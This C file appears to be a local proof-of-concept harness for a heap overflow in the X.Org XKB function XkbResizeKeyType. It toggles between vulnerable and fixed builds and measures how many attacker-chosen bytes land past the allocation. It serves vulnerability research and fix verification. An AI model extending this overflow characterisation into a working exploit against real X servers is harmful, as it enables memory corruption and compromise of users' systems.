/* Driver for CVE-2026-93518 pinned-function harness.
 * XkbResizeKeyType() is verbatim from pinned xkb/XKBMAlloc.c (21.1.24 or
 * 21.1.25 via -DFIXED). Struct field types and access macros follow the
 * pinned include/xkbstr.h and XKB.h; setup below is a local XKB-state
 * scaffold, not a server request path. No external target is contacted. */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <limits.h>
#include <stddef.h>
#include <stdint.h>

typedef int Bool;
typedef int Status;
typedef unsigned char KeyCode;
typedef unsigned long KeySym;
typedef unsigned long Atom;
#define TRUE 1
#define FALSE 0
#define Success 0
#define BadMatch 1
#define BadAlloc 2
#define BadValue 3

/* XKB.h:348,546,555,575-578 (pinned copy in ../src/pinned/XKB.h). */
#define XkbNumKbdGroups 4
#define XkbMaxKeyCount 248
#define XkbNumVirtualMods 16
#define XkbOneLevelIndex 0
#define XkbTwoLevelIndex 1
#define XkbAlphabeticIndex 2
#define XkbKeypadIndex 3

/* xkbstr.h:79-97,313-327,336-358,440-460 field-for-field. */
typedef struct _XkbMods {
    unsigned char mask;
    unsigned char real_mods;
    unsigned short vmods;
} XkbModsRec, *XkbModsPtr;
typedef struct _XkbKTMapEntry {
    Bool active;
    unsigned char level;
    XkbModsRec mods;
} XkbKTMapEntryRec, *XkbKTMapEntryPtr;
typedef struct _XkbKeyType {
    XkbModsRec mods;
    unsigned char num_levels;
    unsigned char map_count;
    XkbKTMapEntryPtr map;
    XkbModsPtr preserve;
    Atom name;
    Atom *level_names;
} XkbKeyTypeRec, *XkbKeyTypePtr;
typedef struct _XkbSymMapRec {
    unsigned char kt_index[XkbNumKbdGroups];
    unsigned char group_info;
    unsigned char width;
    unsigned short offset;
} XkbSymMapRec, *XkbSymMapPtr;
typedef struct _XkbClientMapRec {
    unsigned char size_types;
    unsigned char num_types;
    XkbKeyTypePtr types;
#ifdef FIXED
    unsigned int size_syms;
    unsigned int num_syms;
#else
    unsigned short size_syms;
    unsigned short num_syms;
#endif
    KeySym *syms;
    XkbSymMapPtr key_sym_map;
    unsigned char *modmap;
} XkbClientMapRec, *XkbClientMapPtr;
typedef struct _XkbDesc {
    unsigned int defined;
    unsigned short flags;
    unsigned short device_spec;
    KeyCode min_key_code;
    KeyCode max_key_code;
    void *ctrls;
    void *server;
    XkbClientMapPtr map;
    void *indicators;
    void *names;
    void *compat;
    void *geom;
} XkbDescRec, *XkbDescPtr;

/* Access macros from the pinned xkbstr.h:356-362,465-478. */
#define XkbNumGroups(g) ((g) & 0x0f)
#define XkbCMKeyGroupInfo(m, k) ((m)->key_sym_map[(k)].group_info)
#define XkbCMKeyNumGroups(m, k) (XkbNumGroups((m)->key_sym_map[(k)].group_info))
#define XkbCMKeyGroupsWidth(m, k) ((m)->key_sym_map[(k)].width)
#define XkbCMKeyTypeIndex(m, k, g) ((m)->key_sym_map[(k)].kt_index[(g) & 0x3])
#define XkbCMKeyNumSyms(m, k) (XkbCMKeyGroupsWidth((m), (k)) * \
                               XkbCMKeyNumGroups((m), (k)))
#define XkbCMKeySymsOffset(m, k) ((m)->key_sym_map[(k)].offset)
#define XkbCMKeySymsPtr(m, k) (&(m)->syms[XkbCMKeySymsOffset((m), (k))])
#define XkbKeyGroupsWidth(d, k) (XkbCMKeyGroupsWidth((d)->map, (k)))
#define XkbKeyNumSyms(d, k) (XkbCMKeyNumSyms((d)->map, (k)))
#define XkbKeyNumGroups(d, k) (XkbCMKeyNumGroups((d)->map, (k)))
#define XkbKeyKeyTypeIndex(d, k, g) (XkbCMKeyTypeIndex((d)->map, (k), (g)))
#define XkbKeySymsPtr(d, k) (XkbCMKeySymsPtr((d)->map, (k)))

#ifdef WRAP_ARENA
/* Layout experiment only: calloc() from a prefilled arena so bytes past the
 * logical allocation are observable. The sink arithmetic is untouched. */
#define ARENA_BYTES (1u << 22)
static unsigned char arena[ARENA_BYTES];
static size_t arena_off;
static unsigned char *g_alloc;
static size_t g_alloc_bytes;
void *__real_calloc(size_t, size_t);
void __real_free(void *);
void *__wrap_calloc(size_t n, size_t s)
{
    size_t bytes = n * s;
    size_t off = (arena_off + 15u) & ~15u;
    if (off + bytes > ARENA_BYTES)
        return NULL;
    memset(&arena[off], 0xcc, bytes);
    g_alloc = &arena[off];
    g_alloc_bytes = bytes;
    arena_off = off + bytes;
    return g_alloc;
}
void __wrap_free(void *p)
{
    if ((unsigned char *) p >= arena &&
        (unsigned char *) p < arena + ARENA_BYTES)
        return;
    __real_free(p);
}
#endif

#ifdef FIXED
#include "fn-fixed.inc"
#else
#include "fn-vuln.inc"
#endif

static XkbDescRec desc;
static XkbClientMapRec cmap;
static XkbKeyTypeRec types[6];
static XkbSymMapRec symmap[XkbMaxKeyCount + 8];
static KeySym *old_syms;

static void setup(int nkeys, int new_levels, KeySym pattern)
{
    int k, g, t;
    memset(&desc, 0, sizeof(desc));
    memset(&cmap, 0, sizeof(cmap));
    memset(types, 0, sizeof(types));
    memset(symmap, 0, sizeof(symmap));

    desc.min_key_code = 8;
    desc.max_key_code = (KeyCode) (8 + nkeys - 1);
    desc.map = &cmap;
    cmap.size_types = 6;
    cmap.num_types = 6;
    cmap.types = types;
    cmap.key_sym_map = symmap;
    for (t = 0; t < 6; t++) {
        types[t].num_levels = 2;
        types[t].map_count = 1;
        types[t].map = malloc(sizeof(XkbKTMapEntryRec));
        memset(types[t].map, 0, sizeof(XkbKTMapEntryRec));
    }
    for (k = 8; k < 8 + nkeys; k++) {
        for (g = 0; g < XkbNumKbdGroups; g++)
            symmap[k].kt_index[g] = 5;
        symmap[k].group_info = XkbNumKbdGroups;
        symmap[k].width = 2;
        symmap[k].offset = (unsigned short) ((k - 8) * 8);
    }
    old_syms = malloc((size_t) nkeys * 8 * sizeof(KeySym));
    for (k = 0; k < nkeys * 8; k++)
        old_syms[k] = pattern;
    cmap.syms = old_syms;
    cmap.size_syms = (unsigned short) (nkeys * 8);
    cmap.num_syms = (unsigned short) (nkeys * 8);
    (void) new_levels;
}

int main(int argc, char **argv)
{
    int nkeys = 248;
    int new_levels = 63;
    KeySym pattern = 0x41414141UL;
    Status rc;

    if (argc > 1)
        nkeys = atoi(argv[1]);
    if (argc > 2)
        new_levels = atoi(argv[2]);
    if (argc > 3)
        pattern = (KeySym) strtoul(argv[3], NULL, 0);
    setup(nkeys, new_levels, pattern);

#ifdef GDB_SINK
    /* GDB breakpoint line is in fn-*.inc; no source is altered here. */
#endif
    rc = XkbResizeKeyType(&desc, 5, 1, FALSE, new_levels);
    printf("RC=%d SIZE_SYMS=%lu NUM_SYMS=%lu NEW_LEVELS=%d PATTERN=0x%lx\n",
           rc, (unsigned long) cmap.size_syms,
           (unsigned long) cmap.num_syms, new_levels, pattern);
#ifdef WRAP_ARENA
    {
        size_t off, first = (size_t) -1;
        unsigned long words = 0;
        KeySym w;
        for (off = g_alloc_bytes; off + sizeof(KeySym) <= ARENA_BYTES;
             off += sizeof(KeySym)) {
            memcpy(&w, &arena[off], sizeof(w));
            if (w == pattern) {
                if (first == (size_t) -1)
                    first = off;
                words++;
            }
            else if (first != (size_t) -1)
                break;
        }
        printf("ALLOC=%zu FULL=%lu FIRST_CHOSEN_OFF=%zd CHOSEN_WORDS=%lu "
               "FIRST=0x%lx EXPECT=0x%lx MATCH=%s\n",
               g_alloc_bytes,
               (unsigned long) (cmap.size_syms * sizeof(KeySym)),
               first == (size_t) -1 ? -1 : (ptrdiff_t) first,
               words,
               first == (size_t) -1 ? 0UL :
                   (unsigned long) *(KeySym *) &arena[first],
               pattern, words > 0 ? "YES" : "NO");
        if (first != (size_t) -1)
            printf("OFFSET=%zu OVERFLOW_START=%zu GAP=%zu CHOSEN_LEN=%zu\n",
                   first, g_alloc_bytes, first - g_alloc_bytes,
                   words * sizeof(KeySym));
    }
#endif
    return 0;
}
